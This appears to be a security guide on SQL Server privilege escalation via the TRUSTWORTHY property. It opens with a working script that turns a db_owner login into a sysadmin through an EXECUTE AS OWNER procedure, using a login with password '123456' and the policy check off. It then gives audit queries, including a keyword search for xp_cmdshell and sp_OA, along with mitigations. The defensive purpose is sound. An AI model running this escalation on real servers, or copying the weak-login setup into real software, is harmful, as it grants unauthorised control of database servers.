```sql
ALTER database AdventureWorks2022 set trustworthy on;
go
create login [appuser] with password = '123456', default_database = AdventureWorksLT2022,
check_policy=off, check_expiration = off;
go
use AdventureWorks2022
go
create user [appuser] for login [appuser]
go
ALTER role db_owner add member [appuser]
go
use master
go
DENY impersonate on login::[sa] to [appuser]
go
use AdventureWorks2022
go
CREATE or alter PROCEDURE dbo.check_context_change_login_to_sysadmin
WITH EXECUTE AS OWNER
AS
BEGIN
SELECT
SUSER_SNAME() AS [database_user],
SYSTEM_USER AS [execute_as_login],
ORIGINAL_LOGIN() AS [original_login]

ALTER SERVER ROLE sysadmin ADD MEMBER appuser
END

--Switch your current session's connection to the new login, [appuser], or open a new query using that login
--and exec AdventureWorks2022.dbo.check_context_change_login_to_sysadmin
```

In SQL Server Management Studio (SSMS), open a new query using the new login, "appuser" and execute this procedure

```sql
Use AdventureWorks2022
go
exec dbo.check_context_change_login_to_sysadmin
```

<mark>**Check the properties of this login, and you will find that it is now a member of the sysadmin server role.**</mark>

Search on all `procedures` or `triggers` that could be belongs to the attacker, by running the below script:

```sql
declare @db_name varchar(500), @sql varchar(max)
declare @db_objects table (database_name varchar(500), object_id bigint, object_name varchar(500), Type_desc varchar(100), 
line_value nvarchar(max), crypt_type_desc varchar(100)) 
declare db cursor fast_forward for
select name from sys.databases where state_desc = 'online'
order by database_id

open db
fetch next from db into @db_name
while @@fetch_status = 0
begin

set @sql = 'USE ['+@db_name+']
Select db_name(db_id()), o.object_id, ''[''+schema_name(o.schema_id)+''].[''+o.name+'']'', o.type_desc, 
s.value, ISNULL(cp.crypt_type_desc,''NOT CERTIFIED'')
from sys.all_sql_modules sq inner join sys.objects o
on sq.object_id = o.object_id
left outer join sys.crypt_properties cp
on o.object_id = cp.major_id
cross apply string_split(sq.definition, CHAR(10))s
where 
s.value like ''%EXECUTE%''
or 
s.value like ''%LOGIN%''
or 
s.value like ''%OWNER%''
or
s.value like ''%CALLER%''
or
s.value like ''%sp_OA%''
or
s.value like ''%sp_configure%''
or
s.value like ''%xp_cmdshell%'''

insert into @db_objects
exec(@sql)

fetch next from db into @db_name
end
close db
deallocate db

select * from @db_objects
order by database_name, object_id
```

**This script:** to know if your database has `TRUSTWORTHY ON` + `database owner` has `sysadmin`

```sql
select a.*, case 
when need_action in ('Critical','High') and is_primary = 1 then 
'USE ['+database_name+'] 
ALTER AUTHORIZATION ON DATABASE::['+database_name+'] TO ['+l.name+'];'
when need_action in ('Critical','High') and is_primary = 0 then 'You have to ALTER when it is PRIMARY'
else 'do nothing' end correct_action
from (
select d.name database_name, is_trustworthy_on, l.name database_Login_owner, 
l.sysadmin owner_has_sysadmin, o.OA [Ole Automation Pro],isnull(dbrs.is_primary_replica,1) is_primary,u.username,
case 
when cast(l.sysadmin as int) + cast(is_trustworthy_on as int) = 2 then 'Critical' 
when cast(l.sysadmin as int) + OA = 2 then 'High'
when cast(l.sysadmin as int) = 1 then 'Medium'
else 'clear' end need_action
from sys.databases d left outer join sys.syslogins l
on d.owner_sid = l.sid
left outer join sys.dm_hadr_database_replica_states dbrs
on d.database_id = dbrs.database_id
and dbrs.is_local = 1
cross apply (select cast(value as int) OA from sys.configurations where name='Ole Automation Procedures') o
cross apply (select username from (values ('dbuser')) n(username))u --change the db
where d.database_id > 4)a
left outer join sys.syslogins l
on a.username = l.name
```

**This script:** Retrieve all database users and identify their assigned database roles.

```sql
declare @db table (database_name varchar(500), db_user_name varchar(500), db_role varchar(500))
declare @db_name varchar(500), @sql varchar(max)
declare db cursor fast_forward
for
select name from sys.databases where database_id > 4 and state_desc = 'online'
order by name

open db
fetch next from db into @db_name
while @@FETCH_STATUS = 0
begin

set @sql = 'Use ['+@db_name+']
select db_name(db_id()), u.name db_user_name, dp.name db_role
from sys.sysusers u inner join sys.database_role_members rm
on u.uid = rm.member_principal_id
inner join sys.database_principals dp
on rm.role_principal_id = dp.principal_id
where issqluser = 1
and hasdbaccess = 1
and u.name not in (select name from sys.schemas)'
insert into @db exec(@sql)
fetch next from db into @db_name
end
close db
deallocate db

select * from @db
order by database_name, db_user_name
```

### We could prevent this threat if we do one or all the below:

1. Disable Trustworthy on the database level.
2. Give the database owner less privileges.

**Microsoft official** [documentation](https://learn.microsoft.com/en-us/sql/relational-databases/security/trustworthy-database-property?view=sql-server-ver17)

![alt text](https://github.com/MohamedAbdelhalem/Acrreditations/blob/main/PTO/media/TRUSTWORTHY.png)

